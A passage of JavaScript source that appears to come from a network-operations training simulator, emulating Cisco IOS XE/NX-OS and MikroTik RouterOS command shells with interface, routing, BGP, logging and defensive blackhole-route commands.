      for (const r of rows) env.out(pad(r.w.nh, 18) + lpad(r.w.as, 10) + lpad(1000 + hash(r.w.nh + upH) % 9000, 11) + lpad(1000 + hash(r.w.nh + 'o' + upH) % 9000, 11) + '       0       ' + (r.up ? 0 : 1) + ' ' + lpad(r.t, 11) + ' ' + (r.up ? 'Establ' : 'Active'), r.up ? null : 'err');
      if (rows.some((r) => r.up)) env.out('  inet.0: 1/1/1/0');
      return;
    }
    env.lines(['BGP router identifier ' + (l3(state, dev).find((n) => n.role === 'mgmt') || { ip: '10.0.0.1' }).ip + ', local AS number 64512', 'BGP table version is ' + (10 + upH % 90) + ', main routing table version ' + (10 + upH % 90), '', 'Neighbor        V           AS MsgRcvd MsgSent   TblVer  InQ OutQ Up/Down  State/PfxRcd']);
    for (const r of rows) env.out(pad(r.w.nh, 16) + '4' + lpad(r.w.as, 13) + lpad(1000 + hash(r.w.nh) % 9000, 8) + lpad(900 + hash(r.w.nh + 'o') % 9000, 8) + lpad(10 + upH % 90, 9) + '    0    0 ' + pad(r.t, 8) + ' ' + (r.up ? '1' : 'Active'), r.up ? null : 'err');
  }
  function ciscoLogging(env, nx, opts) {
    const { state, dev } = env;
    const lines = logLines(state, dev, nx ? 'nxos' : 'iosxe');
    if (!nx) env.lines(['Syslog logging: enabled (0 messages dropped, 3 messages rate-limited, 0 flushes, 0 overruns, xml disabled, filtering disabled)', '    Console logging: level debugging, ' + (200 + lines.length) + ' messages logged, xml disabled,', '    Buffer logging:  level debugging, ' + (200 + lines.length) + ' messages logged, xml disabled,', '', 'Log Buffer (102400 bytes):']);
    let list = lines;
    if (opts && opts.last) list = list.slice(-opts.last);
    if (!list.length) return env.dim(nx ? '(log vazio)' : '');
    for (const x of list) {
      const c = T.clock(x.h, x.s);
      const ts = nx ? c.Y + ' ' + c.mon + ' ' + z2(c.D) + ' ' + z2(c.hh) + ':' + z2(c.mm) + ':' + z2(c.ss) + ' ' + dev.name + ' ' : '*' + T.sysTime(c) + '.' + String(hash(x.m) % 1000).padStart(3, '0') + ': ';
      env.out(ts + x.m, /ERR_DISABLE|BPDUGUARD|ERROR_DISABLED|FAIL/.test(x.m) ? 'err' : x.bad ? 'warn' : null);
    }
  }
  function ciscoRunIf(env, ifc) {
    const { state, dev } = env;
    const ps = T.portStatus(state, dev, ifc.name);
    const shut = dcim().ifaceState(state, dev.id, ifc.name) === 'admin-down';
    const v = portVlan(state, ps);
    const lines = ['Building configuration...', '', 'Current configuration : 212 bytes', '!', 'interface ' + longName(ifc.name)];
    if (peerLabel(state, ps)) lines.push(' description ' + peerLabel(state, ps));
    if (v === 'trunk') lines.push(' switchport mode trunk', ' switchport trunk allowed vlan 10,20,' + (vlanList(state).filter((x) => x.vid >= 100).map((x) => x.vid).join(',') || '100'));
    else if (v === '10') lines.push(' switchport access vlan 10', ' switchport mode access', ' spanning-tree portfast', ' spanning-tree bpduguard enable');
    else if (v === 'routed') { const w = l3(state, dev).find((n) => n.iface === ifc.name); lines.push(' ip address ' + (w ? w.ip + ' 255.255.255.252' : 'dhcp')); }
    if (shut) lines.push(' shutdown');
    lines.push('end');
    env.lines(lines);
  }

  function ciscoShow(env, args, line, prompt, nx) {
    const { state, dev } = env;
    const list = nx ? SHOW_NX : SHOW_IOS;
    if (!args.length) { env.err('% Incomplete command.'); return; }
    if (args[0] === '?') return env.lines(list.map((x) => '  ' + x));
    const w = kw(args[0], list);
    if (w === '?') { env.err('% Ambiguous command:  "' + line.trim() + '"'); return; }
    if (!w) return ciscoErr(env, line, args[0], prompt);
    const a1 = args[1] ? args[1].toLowerCase() : '';
    switch (w) {
      case 'version': return ciscoVersion(env, nx);
      case 'inventory': return ciscoInventory(env, nx);
      case 'clock': { const c = env.now(); return env.out('*' + z2(c.hh) + ':' + z2(c.mm) + ':' + z2(c.ss) + '.' + (hash(c.ss) % 1000) + ' BRT ' + c.dow + ' ' + c.mon + ' ' + c.D + ' ' + c.Y); }
      case 'environment': return ciscoEnv(env, nx);
      case 'logging': {
        const li = args.indexOf('last');
        return ciscoLogging(env, nx, { last: li >= 0 ? +args[li + 1] || 10 : null });
      }
      case 'vlan': return ciscoVlan(env);
      case 'mac': return ciscoMac(env, nx);
      case 'lldp': case 'cdp': {
        if (!a1 || kw(a1, ['neighbors']) !== 'neighbors') return env.err('% Incomplete command.');
        return ciscoLldp(env, nx);
      }
      case 'bgp': return bgpSummary(env, 'cisco');
      case 'ip': {
        const s = kw(a1, ['interface', 'route', 'bgp']);
        if (s === 'interface') return showIpIntBrief(env, nx);
        if (s === 'route') return ciscoRoute(env, nx);
        if (s === 'bgp') return bgpSummary(env, 'cisco');
        return a1 ? ciscoErr(env, line, args[1], prompt) : env.err('% Incomplete command.');
      }
      case 'errdisable': return env.lines(['ErrDisable Reason            Timer Status', '-----------------            --------------', 'bpduguard                    Disabled', 'link-flap                    Disabled', 'udld                         Disabled', '', 'Timer interval: 300 seconds', '', 'Interfaces that will be enabled at the next timeout:', '', '(recuperação automática desativada: faça shutdown / no shutdown na porta)']);
      case 'running-config': {
        if (kw(a1, ['interface']) === 'interface') {
          const ifc = findIface(dev, args.slice(2).join(''));
          if (!ifc) return ciscoErr(env, line, args[2] || '', prompt);
          return ciscoRunIf(env, ifc);
        }
        env.lines(['Building configuration...', '', '!', 'hostname ' + dev.name, '!', 'vlan 10', ' name OOB-MGMT', 'vlan 20', ' name SERVIDORES', '!']);
        for (const i of ifaces(dev)) if (dcim().ifaceState(state, dev.id, i.name) === 'admin-down') env.lines(['interface ' + longName(i.name), ' shutdown', '!']);
        return env.lines(['(use "show running-config interface <porta>" para ver uma porta)', 'end']);
      }
      case 'interfaces': case 'interface': {
        if (!a1) { for (const i of ifaces(dev)) showIntDetail(env, i, nx); return; }
        if (kw(a1, ['status']) === 'status') {
          const f = args[2] ? kw(args[2], ['err-disabled', 'connected', 'notconnect', 'disabled']) : null;
          return showIntStatus(env, nx, f);
        }
        if (nx && kw(a1, ['brief']) === 'brief') return showNxBrief(env);
        const ifc = findIface(dev, args.slice(1).join(''));
        if (!ifc) return ciscoErr(env, line, args[1], prompt);
        return showIntDetail(env, ifc, nx);
      }
      default: return env.err('% Incomplete command.');
    }
  }

  function ciscoShell(nx) {
    const EXEC = ['show', 'configure', 'ping', 'traceroute', 'write', 'copy', 'terminal', 'exit', 'quit', 'logout', 'clear', 'reload', 'help'];
    const CONF = ['interface', 'hostname', 'end', 'exit', 'do', 'errdisable', 'no', 'spanning-tree', 'vlan', 'ip'];
    const IF = ['shutdown', 'no', 'description', 'switchport', 'speed', 'duplex', 'spanning-tree', 'exit', 'end', 'do', 'interface'];
    const sh = {
      prompt(env) { return env.dev.name + ciscoPromptSuffix(env.ctx); },
      banner(env) {
        env.out('');
        env.out(nx ? 'Cisco Nexus Operating System (NX-OS) Software' : 'User Access Verification', 'dim');
        env.out('');
      },
      help(env) {
        env.hl((nx ? 'Cisco NX-OS' : 'Cisco IOS XE') + ' — ' + EQ[env.dev.model].name + '. Abreviações valem (sh int st = show interfaces status).');
        env.lines([
          '  show version | inventory | environment' + (nx ? '' : ' all') + ' | clock',
          '  show interfaces status [err-disabled]' + (nx ? ' · show interface brief' : '') + ' · show ip interface brief',
          '  show interfaces <porta> · show running-config interface <porta>',
          '  show lldp neighbors · show vlan brief · show mac address-table',
          '  show logging · show ip route' + (cat(env.dev) === 'router' ? ' · show ip bgp summary' : ''),
          '  configure terminal → interface <porta> → shutdown / no shutdown → end → write memory',
          '  Porta em err-disable: entre na interface e faça "shutdown" seguido de "no shutdown".',
          '  Segurança (config): no ip http server · no ip http secure-server · ip route <IP> 255.255.255.255 Null0 (RTBH)',
          '  Pipes: | include X · | exclude X · | begin X · | count',
        ]);
      },
      exec(env, argv, line) {
        const ctx = env.ctx;
        const prompt = sh.prompt(env);
        const { state, dev } = env;
        if (argv[argv.length - 1] === '?' || line.endsWith('?')) {
          const words = argv.filter((w) => w !== '?');
          if (!words.length) return env.lines((ctx.mode === 'exec' ? EXEC : ctx.mode === 'config' ? CONF : IF).map((x) => '  ' + x));
          if (kw(words[0], EXEC) === 'show') return env.lines((nx ? SHOW_NX : SHOW_IOS).map((x) => '  ' + x));
          return env.out('  <cr>');
        }
        if (ctx.mode !== 'exec' && kw(argv[0], ['do']) === 'do') {
          const sub = argv.slice(1);
          const saved = ctx.mode;
          ctx.mode = 'exec';
          sh.exec(env, sub, line.replace(/^\s*do\s+/i, ''));
          if (ctx.mode === 'exec') ctx.mode = saved;
          return;
        }
        if (ctx.mode === 'exec') {
          const w = kw(argv[0], EXEC);
          if (w === '?') return env.err('% Ambiguous command:  "' + line.trim() + '"');
          switch (w) {
            case 'show': return ciscoShow(env, argv.slice(1), line, prompt, nx);
            case 'help': return sh.help(env);
            case 'configure': {
              if (argv[1] && kw(argv[1], ['terminal']) !== 'terminal') return ciscoErr(env, line, argv[1], prompt);
              ctx.mode = 'config';
              return env.out('Enter configuration commands, one per line.  End with CNTL/Z.');
            }
            case 'write': case 'copy':
              env.out(nx ? '[########################################] 100%' : 'Building configuration...');
              return env.ok(nx ? 'Copy complete.' : '[OK]');
            case 'terminal': return;
            case 'clear': return;
            case 'reload': return env.err('% Reload bloqueado neste NOC (equipamento em produção).');
            case 'ping': {
              if (!argv[1]) return env.err('% Incomplete command.');
              const r = T.resolve(state, argv[1]);
              const res = T.reach(state, env.snap, r);
              env.out('Type escape sequence to abort.');
              env.out('Sending 5, 100-byte ICMP Echos to ' + (r ? r.ip : argv[1]) + ', timeout is 2 seconds:');
              env.out(res.ok ? '!!!!!' : '.....', res.ok ? 'ok' : 'err');
              return env.out('Success rate is ' + (res.ok ? 100 : 0) + ' percent (' + (res.ok ? 5 : 0) + '/5)' + (res.ok ? ', round-trip min/avg/max = 1/1/2 ms' : ''));
            }
            case 'traceroute': return argv[1] ? T.traceroute(env, argv[1]) : env.err('% Incomplete command.');
            case 'exit': case 'quit': case 'logout':
              env.pop();
              return env.dim('Connection to ' + dev.name + ' closed.');
            default: return ciscoErr(env, line, argv[0], prompt);
          }
        }
        // Modos de configuração
        const lw = argv[0].toLowerCase();
        if (lw === 'end' || lw === '^z') { ctx.mode = 'exec'; ctx.iface = null; return; }
        if (kw(lw, ['exit']) === 'exit') { if (ctx.mode === 'config-if') { ctx.mode = 'config'; ctx.iface = null; } else ctx.mode = 'exec'; return; }
        if (kw(lw, ['interface']) === 'interface') {
          if (argv[1] && kw(argv[1], ['range']) === 'range') return env.err('% "interface range" não suportado no simulador: configure uma porta por vez.');
          const ifc = findIface(dev, argv.slice(1).join(''));
          if (!argv[1]) return env.err('% Incomplete command.');
          if (!ifc) return ciscoErr(env, line, argv[1], prompt);
          ctx.mode = 'config-if';
          ctx.iface = ifc.name;
          return;
        }
        if (ctx.mode === 'config') {
          const r = ciscoSecurity(env, argv);
          if (r !== undefined) return r;
          const w = kw(lw, CONF);
          if (w === 'hostname') return env.dim('(o hostname é gerenciado pelo DCIM: renomeie o equipamento lá)');
          if (w === 'errdisable' || w === 'spanning-tree' || w === 'vlan' || w === 'no') return; // aceitos, sem efeito no simulador
          return ciscoErr(env, line, argv[0], prompt);
        }
        // config-if
        const neg = kw(lw, ['no']) === 'no';
        const w = kw(neg ? argv[1] : argv[0], IF);
        if (w === 'shutdown') {
          const before = T.portStatus(state, dev, ctx.iface).st;
          dcim().setAdmin(state, dev.id, ctx.iface, neg);
          const after = T.portStatus(state, dev, ctx.iface).st;
          const L = longName(ctx.iface);
          const c = env.now();
          const ts = nx ? '' : '*' + T.sysTime(c) + '.' + String(hash(L + c.ss) % 1000).padStart(3, '0') + ': ';
          if (!neg) {
            if (before !== 'disabled') env.out(ts + (nx ? '%ETHPORT-5-IF_DOWN_ADMIN_DOWN: Interface ' + L + ' is down (Administratively down)' : '%LINK-5-CHANGED: Interface ' + L + ', changed state to administratively down'), 'warn');
          } else if (after === 'connected') {
            env.out(ts + (nx ? '%ETHPORT-5-IF_UP: Interface ' + L + ' is up in mode trunk' : '%LINK-3-UPDOWN: Interface ' + L + ', changed state to up'), 'ok');
            if (!nx) env.out(ts.replace(/\.\d{3}: $/, '.' + String(hash(L + c.ss + 1) % 1000).padStart(3, '0') + ': ') + '%LINEPROTO-5-UPDOWN: Line protocol on Interface ' + L + ', changed state to up', 'ok');
          } else if (after === 'err-disabled') {
            env.dim('(porta continua em err-disable: faça "shutdown" antes de "no shutdown")');
          } else if (!nx) env.out(ts + '%LINK-3-UPDOWN: Interface ' + L + ', changed state to down', 'warn');
          return;
        }
        if (w === 'description' || w === 'switchport' || w === 'speed' || w === 'duplex' || w === 'spanning-tree') return;
        if (w === 'do') return;
        return ciscoErr(env, line, argv[0], prompt);
      },
      complete(env, parts) {
        const ctx = env.ctx;
        if (parts.length <= 1) return ctx.mode === 'exec' ? EXEC : ctx.mode === 'config' ? CONF : IF;
        const p0 = parts[0].toLowerCase();
        if (kw(p0, EXEC) === 'show' && parts.length === 2) return nx ? SHOW_NX : SHOW_IOS;
        if (kw(p0, EXEC) === 'show' && parts.length === 3) {
          const s = kw(parts[1], nx ? SHOW_NX : SHOW_IOS);
          if (s === 'interfaces' || s === 'interface') return ['status', 'brief'].concat(ifaces(env.dev).map((i) => i.name));
          if (s === 'ip') return ['interface', 'route', 'bgp'];
          if (s === 'lldp' || s === 'cdp') return ['neighbors'];
          if (s === 'running-config') return ['interface'];
          if (s === 'vlan') return ['brief'];
          if (s === 'mac') return ['address-table'];
          return [];
        }
        if (kw(p0, ['interface']) === 'interface' || kw(p0, EXEC) === 'show') return ifaces(env.dev).map((i) => i.name).concat(['err-disabled', 'brief']);
        if (kw(p0, EXEC) === 'configure') return ['terminal'];
        if (p0 === 'no') return ['shutdown'];
        return [];
      },
    };
    return sh;
  }

  T.shells.iosxe = ciscoShell(false);
  T.shells.nxos = ciscoShell(true);

  /**
   * Segurança no IOS XE (modo config): ip route <ip> 255.255.255.255 Null0 (RTBH)
   * e no ip http server / no ip http secure-server (fecha a interface web).
   */
  function ciscoSecurity(env, argv) {
    const { state, dev } = env;
    const SEC = DCT.sim.security;
    const neg = kw(argv[0], ['no']) === 'no';
    const a = (neg ? argv.slice(1) : argv).map((x) => x.toLowerCase());
    if (kw(a[0], ['ip']) !== 'ip') return undefined;
    const sub = kw(a[1], ['route', 'http']);
    if (sub === 'http') {
      const which = kw(a[2], ['server', 'secure-server', 'authentication', 'access-class']);
      if (which !== 'server' && which !== 'secure-server') return null;
      const c = SEC.cisco(state, dev);
      c[which === 'server' ? 'http' : 'https'] = !neg;
      SEC.recheck(state, dev);
      return null;
    }
    if (sub === 'route') {
      const [ip, mask, nh] = (neg ? argv.slice(1) : argv).slice(2);
      if (!ip || !mask) return env.err('% Incomplete command.');
      if (mask !== '255.255.255.255' || !/^null0$/i.test(nh || '')) return env.dim('(simulador: só rotas /32 para Null0 são usadas, para blackhole/RTBH)');
      if (!SEC.edges(state).some((d) => d.id === dev.id)) return env.err('% Este roteador não fala BGP com a operadora: o blackhole precisa sair do roteador de borda.');
      const res = neg ? SEC.removeBlackhole(state, ip) : SEC.addBlackhole(state, ip, 'router');
      if (!res.ok) return env.err('% ' + res.msg);
      return neg ? null : env.dim('(redistribuída no BGP com a community 65535:666: a operadora descarta o tráfego para ' + ip + ')');
    }
    return undefined;
  }

  // =====================================================================
  //  MikroTik RouterOS 7
  // =====================================================================
  const ROS_MENUS = ['interface', 'interface ethernet', 'interface bridge', 'ip', 'ip address', 'ip route', 'ip neighbor', 'ip arp', 'ip service', 'ip firewall', 'ip firewall filter', 'system', 'system resource', 'system health', 'system identity', 'system routerboard', 'system clock', 'system scheduler', 'log', 'routing', 'routing bgp', 'routing bgp session', 'tool', 'user'];
  const ROS_TOP = ['interface', 'ip', 'system', 'log', 'routing', 'ping', 'export', 'tool', 'user', 'quit'];
  const rosBoard = { sw_crs326: { name: 'CRS326-24G-2S+', cpu: 'ARMv7', cpus: 1, mhz: 800, mem: 512, arch: 'arm' }, rt_ccr2004: { name: 'CCR2004-16G-2S+', cpu: 'ARM64', cpus: 4, mhz: 1700, mem: 4096, arch: 'arm64' }, rt_ccr2116: { name: 'CCR2116-12G-4S+', cpu: 'ARM64', cpus: 16, mhz: 2000, mem: 16384, arch: 'arm64' } };
  function rosResolveMenu(ctx, words) {
    let path = words[0] && words[0].startsWith('/') ? [] : (ctx.menu ? ctx.menu.split(' ') : []);
    const rest = [];
    const toks = [];
    for (const w of words) {
      if (w === '/') { path = []; continue; }
      // Argumentos chave=valor (dst-address=203.0.113.5/32) não são caminhos de menu.
      for (const part of (w.includes('=') ? [w] : w.split('/').filter((x, i) => x || i > 0))) toks.push(part);
      if (w.startsWith('/') && !toks.length) path = [];
    }
    let i = 0;
    for (; i < toks.length; i++) {
      const t = toks[i];
      if (t === '..') { path.pop(); continue; }
      const cand = ROS_MENUS.filter((mn) => mn.split(' ').length === path.length + 1 && mn.startsWith(path.concat(['']).join(' ').trimStart()));
      const names = cand.map((mn) => mn.split(' ').pop());
      const k = kw(t, names);
      if (k && k !== '?') { path.push(k); continue; }
      break;
    }
    for (; i < toks.length; i++) rest.push(toks[i]);
    return { menu: path.join(' '), rest };
  }
  function rosPrintInterfaces(env, ether) {
    const { state, dev } = env;
    const flags = ether ? 'Flags: R - RUNNING; S - SLAVE; X - DISABLED' : 'Flags: R - RUNNING; S - SLAVE; X - DISABLED';
    env.out(flags);
    env.out('Columns: NAME, TYPE, ACTUAL-MTU, L2MTU, MAX-L2MTU, MAC-ADDRESS');
    const rows = [];
    let n = 0;
    const isSw = cat(dev) === 'switch';
    for (const i of ifaces(dev)) {
      const ps = T.portStatus(state, dev, i.name);
      const fl = (ps.st === 'connected' ? 'R' : ' ') + (isSw ? 'S' : ' ');
      const disabled = ps.st === 'disabled' ? 'X' : ' ';
      if (ps.st === 'err-disabled') rows.push({ c: ';;; loop protect: loop detected, port disabled', cls: 'err' });
      rows.push({ r: [lpad(n++, 2), (disabled === 'X' ? ' X' : fl), i.name, 'ether', '1500', '1592', i.mbps >= 10000 ? '10218' : '10218', T.mac(dev.id + i.name, 'MikroTik').toUpperCase()], cls: ps.st === 'disabled' ? 'warn' : ps.st === 'err-disabled' ? 'err' : null });
    }
    if (!ether) {
      rows.push({ r: [lpad(n++, 2), 'R ', 'bridge', 'bridge', '1500', '1592', '', T.mac(dev.id + 'bridge', 'MikroTik').toUpperCase()] });
      for (const nn of l3(state, dev)) if (nn.vid && !nn.wan) rows.push({ r: [lpad(n++, 2), 'R ', 'vlan' + nn.vid, 'vlan', '1500', '1588', '', T.mac(dev.id + 'bridge', 'MikroTik').toUpperCase()] });
    }
    const t = table([' #', '  ', 'NAME', 'TYPE', 'ACTUAL-MTU', 'L2MTU', 'MAX-L2MTU', 'MAC-ADDRESS'], rows.filter((x) => x.r).map((x) => x.r), ['r', 'l', 'l', 'l', 'r', 'r', 'r', 'l'], 1);
    env.out(t[0]);
    let k = 1;
    for (const x of rows) {
      if (x.c) { env.out('    ' + x.c, x.cls); continue; }
      env.out(t[k++], x.cls);
    }
  }
  function rosSetIface(env, which, enable) {
    const { state, dev } = env;
    if (!which) return env.err('expected end of command (line 1 column 1)');
    const targets = which.split(',');
    for (const t of targets) {
      let ifc = null;
      if (/^\d+$/.test(t)) ifc = ifaces(dev)[+t];
      else ifc = ifaces(dev).find((i) => i.name === t.replace(/^numbers=/, '').replace(/"/g, ''));
      if (!ifc) return env.err('no such item');
      dcim().setAdmin(state, dev.id, ifc.name, enable);
    }
  }
  function rosLog(env) {
    const lines = logLines(env.state, env.dev, 'routeros');
    if (!lines.length) return env.dim('(log vazio)');
    for (const x of lines) {
      const c = T.clock(x.h, x.s);
      env.out(c.Y + '-' + z2(c.M) + '-' + z2(c.D) + ' ' + z2(c.hh) + ':' + z2(c.mm) + ':' + z2(c.ss) + ' ' + x.m, /error|critical|warning/.test(x.m) ? 'err' : x.bad ? 'warn' : null);
    }
  }
  function rosUptime(state, dev, secs) {
    const h = upHours(state, dev);
    const w = Math.floor(h / 168), d = Math.floor((h % 168) / 24);
    return (w ? w + 'w' : '') + (d ? d + 'd' : '') + (h % 24) + 'h' + Math.floor(secs / 60) + 'm' + (secs % 60) + 's';
  }
  function rosExec(env, menu, rest, line) {
    const { state, dev } = env;
    const cmd = (rest[0] || '').toLowerCase();
    const args = rest.slice(1);
    const b = rosBoard[dev.model];
    if (!cmd) { env.ctx.menu = menu; return; }
    const isPrint = kw(cmd, ['print']) === 'print';
    if (menu === '' && kw(cmd, ['export']) === 'export') {
      env.out('# ' + T.clock(state.time.hour, env.session.secs).mon.toLowerCase() + '/' + z2(T.clock(state.time.hour, 0).D) + '/' + T.clock(state.time.hour, 0).Y + ' by RouterOS 7.16.1');
      env.out('# model = ' + b.name);
      env.out('# serial number = ' + T.serial(dev));
      env.out('/interface ethernet');
      for (const i of ifaces(dev)) if (dcim().ifaceState(state, dev.id, i.name) === 'admin-down') env.out('set [ find default-name=' + i.name + ' ] disabled=yes');
      env.out('/ip address');
      for (const n of l3(state, dev)) env.out('add address=' + n.ip + '/' + n.len + ' interface=' + (n.wan ? n.iface : n.vid ? 'vlan' + n.vid : 'bridge') + ' network=' + n.net.split('/')[0]);
      return env.out('/system identity\nset name=' + dev.name);
    }
    if (menu === '' && kw(cmd, ['ping']) === 'ping') {
      const host = args.find((a) => !a.includes('='));
      if (!host) return env.err('expected end of command');
      const r = T.resolve(state, host);
      const res = T.reach(state, env.snap, r);
      env.out('  SEQ HOST                                     SIZE TTL TIME       STATUS');
      for (let i = 0; i < 4; i++) env.out(lpad(i, 5) + ' ' + pad(r ? r.ip : host, 40) + '   ' + (res.ok ? '56  64 ' + (hash(host + i) % 900) + 'us' : '                    timeout'), res.ok ? null : 'err');
      return env.out('    sent=4 received=' + (res.ok ? 4 : 0) + ' packet-loss=' + (res.ok ? 0 : 100) + '%');
    }
    if (menu === '' && cmd === 'quit') { env.pop(); return env.dim('interrupted\nConnection to ' + dev.name + ' closed.'); }
    if (menu === 'interface' || menu === 'interface ethernet') {
      if (isPrint) return rosPrintInterfaces(env, menu === 'interface ethernet');
      if (kw(cmd, ['disable']) === 'disable') return rosSetIface(env, args[0], false);
      if (kw(cmd, ['enable']) === 'enable') return rosSetIface(env, args[0], true);
      if (kw(cmd, ['set']) === 'set') {
        const d = args.find((a) => a.startsWith('disabled='));
        if (!d) return env.err('expected end of command (line 1 column ' + (line.length + 1) + ')');
        return rosSetIface(env, args[0], !/=(yes|true)/.test(d));
      }
      if (kw(cmd, ['monitor']) === 'monitor' && menu === 'interface ethernet') {
        const ifc = ifaces(dev).find((i) => i.name === args[0]) || ifaces(dev)[+args[0]];
        if (!ifc) return env.err('no such item');
        const ps = T.portStatus(state, dev, ifc.name);
        return env.lines(['                      name: ' + ifc.name, '                    status: ' + (ps.st === 'connected' ? 'link-ok' : 'no-link'), '          auto-negotiation: ' + (ifc.media === 'copper' ? 'done' : 'disabled'), '                      rate: ' + (ps.st === 'connected' ? speedTxt(ps.mbps) + 'bps' : ''), '               full-duplex: ' + (ps.st === 'connected' ? 'yes' : 'no'), '      loop-protect-status: ' + (ps.st === 'err-disabled' ? 'disable' : 'on')]);
      }
    }
    if (menu === 'ip address' && isPrint) {
      env.lines(['Flags: D - DYNAMIC', 'Columns: ADDRESS, NETWORK, INTERFACE']);
      return env.lines(table(['#', 'ADDRESS', 'NETWORK', 'INTERFACE'], l3(state, dev).map((n, i) => [String(i), n.ip + '/' + n.len, n.net.split('/')[0], n.wan ? n.iface : n.vid ? 'vlan' + n.vid : 'bridge']), null, 2));
    }
    if (menu === 'ip route' && isPrint) {
      env.lines(['Flags: D - DYNAMIC; A - ACTIVE; c - CONNECT, s - STATIC', 'Columns: DST-ADDRESS, GATEWAY, DISTANCE']);
      const rows = [];
      const nets = l3(state, dev);
      if (cat(dev) === 'router') {
        for (const w of nets.filter((n) => n.wan)) {
          const up = T.portStatus(state, dev, w.iface).st === 'connected';
          rows.push([(up ? 'As' : ' s') + '  ', '0.0.0.0/0', w.nh, w.wan === 'primary' ? '1' : '2']);
        }
      } else rows.push(['As  ', '0.0.0.0/0', '10.0.0.1', '1']);
      for (const n of nets) {
        if (n.wan && T.portStatus(state, dev, n.iface).st !== 'connected') continue;
        rows.push(['DAc ', n.net, n.wan ? n.iface : n.vid ? 'vlan' + n.vid : 'bridge', '0']);
      }
      if (DCT.sim.security.edges(state).some((d) => d.id === dev.id)) for (const bh of state.security.blackholes.filter((x) => x.by === 'router')) rows.push(['Asb ', bh.ip + '/32', 'blackhole', '1']);
      return table(['    ', 'DST-ADDRESS', 'GATEWAY', 'DISTANCE'], rows, null, 1).forEach((l, k) => env.out(l, k && /^ s/.test(l) ? 'warn' : null));
    }
    if ((menu === 'ip neighbor') && isPrint) {
      const nb = neighbors(state, dev);
      env.out('Columns: INTERFACE, ADDRESS, MAC-ADDRESS, IDENTITY, PLATFORM, BOARD');
      return env.lines(table(['#', 'INTERFACE', 'ADDRESS', 'MAC-ADDRESS', 'IDENTITY', 'PLATFORM', 'BOARD'], nb.map((n, i) => [String(i), n.local, n.ip || '', n.mac.toUpperCase(), n.sys, n.platform.split(' ')[0], n.board.replace(/^(Dell|HPE|Lenovo|Supermicro|Cisco|MikroTik|Juniper) /, '')]), null, 1));
    }
    if (menu === 'ip arp' && isPrint) {
      env.out('Flags: D - DYNAMIC; C - COMPLETE');
      return env.lines(table(['#', '', 'ADDRESS', 'MAC-ADDRESS', 'INTERFACE'], neighbors(state, dev).filter((n) => n.ip).map((n, i) => [String(i), 'DC', n.ip, n.mac.toUpperCase(), 'vlan' + (n.caps === 'O' ? 10 : 20)]), null, 1));
    }
    if (menu === 'system resource' && isPrint) {
      const util = 2 + hash(state.time.hour + dev.id) % 9;
      return env.lines([
        '                   uptime: ' + rosUptime(state, dev, env.session.secs),
        '                  version: 7.16.1 (stable)',
        '               build-time: 2024-10-10 14:03:05',
        '         factory-software: 7.1',
        '              free-memory: ' + (b.mem * 0.83 / 1024).toFixed(1) + 'GiB',
        '             total-memory: ' + (b.mem / 1024).toFixed(1) + 'GiB',
        '                      cpu: ' + b.cpu,
        '                cpu-count: ' + b.cpus,
        '            cpu-frequency: ' + b.mhz + 'MHz',
        '                 cpu-load: ' + util + '%',
        '           free-hdd-space: 87.6MiB',
        '          total-hdd-space: 128.0MiB',
        '        architecture-name: ' + b.arch,
        '               board-name: ' + b.name,
        '                 platform: MikroTik',
      ]);
    }
    if (menu === 'system health' && isPrint) {
      const inlet = Math.round(env.snap.rackInlet[dev.rackId] || 22);
      const feeds = dev.feeds || dcim().feedsOf(dev);
      const tripped = dcim().trippedFeeds(state, dev.rackId);
      env.out('Columns: NAME, VALUE, TYPE');
      const rows = [['0', 'cpu-temperature', String(inlet + 24), 'C'], ['1', 'board-temperature1', String(inlet + 9), 'C']];
      if (feeds.length > 1) feeds.forEach((f, k) => rows.push([String(rows.length), 'psu' + (k + 1) + '-state', tripped.includes(f) ? 'fail' : 'ok', '']));
      if (cat(dev) === 'router') rows.push([String(rows.length), 'fan1-speed', String(5000 + inlet * 30), 'RPM'], [String(rows.length + 1), 'fan2-speed', String(4980 + inlet * 30), 'RPM']);
      return table(['#', 'NAME', 'VALUE', 'TYPE'], rows, null, 2).forEach((l) => env.out(l, / fail/.test(l) ? 'err' : null));
    }
    if (menu === 'system identity' && isPrint) return env.out('  name: ' + dev.name);
    if (menu === 'system identity' && kw(cmd, ['set']) === 'set') return env.dim('(o nome é gerenciado pelo DCIM: renomeie o equipamento lá)');
    if (menu === 'system routerboard' && isPrint) return env.lines(['       routerboard: yes', '             model: ' + b.name, '     serial-number: ' + T.serial(dev), '     firmware-type: ' + (b.arch === 'arm' ? 'dx3230L' : 'al52390'), '  factory-firmware: 7.1', '  current-firmware: 7.16.1', '  upgrade-firmware: 7.16.1']);
    if (menu === 'system clock' && isPrint) { const c = env.now(); return env.lines(['                  time: ' + z2(c.hh) + ':' + z2(c.mm) + ':' + z2(c.ss), '                  date: ' + c.Y + '-' + z2(c.M) + '-' + z2(c.D), '  time-zone-autodetect: yes', '        time-zone-name: America/Sao_Paulo', '            gmt-offset: -03:00']); }
    if (menu === 'system' && kw(cmd, ['reboot']) === 'reboot') return env.err('(reboot bloqueado neste NOC: equipamento em produção)');
    if (menu === 'log' && isPrint) return rosLog(env);
    if (menu === 'routing bgp session' && isPrint) {
      const wans = l3(state, dev).filter((n) => n.wan);
      if (!wans.length) return env.out('Flags: E - ESTABLISHED');
      env.out('Flags: E - ESTABLISHED');
      return wans.forEach((w, i) => {
        const up = T.portStatus(state, dev, w.iface).st === 'connected';
        env.out(' ' + i + ' ' + (up ? 'E' : ' ') + ' remote.address=' + w.nh + ' .as=' + w.as + ' local.address=' + w.ip + ' .as=64512 prefix-count=' + (up ? 1 : 0) + ' uptime=' + (up ? rosUptime(state, dev, 0) : ''), up ? null : 'err');
      });
    }
    const sec = rosSecurity(env, menu, cmd, args, isPrint);
    if (sec !== undefined) return sec;
    if (cmd === '?' || cmd === 'help') return env.out('print  ' + (menu.startsWith('interface') ? 'enable  disable  set  monitor' : ''));
    return env.err('bad command name ' + cmd + ' (line 1 column ' + (Math.max(1, line.indexOf(rest[0]) + 1)) + ')');
  }
  /**
   * Segurança no RouterOS: serviços de gerência, firewall de input, rotas
   * blackhole (RTBH), agendador e usuários (limpeza de invasão) e torch.
   * Retorna undefined quando o comando não é deste grupo.
   */
  function rosSecurity(env, menu, cmd, args, isPrint) {
    const { state, dev } = env;
    const SEC = DCT.sim.security;
    const r = SEC.ros(state, dev);
    const isEdge = SEC.edges(state).some((d) => d.id === dev.id);
    const joined = args.join(' ');
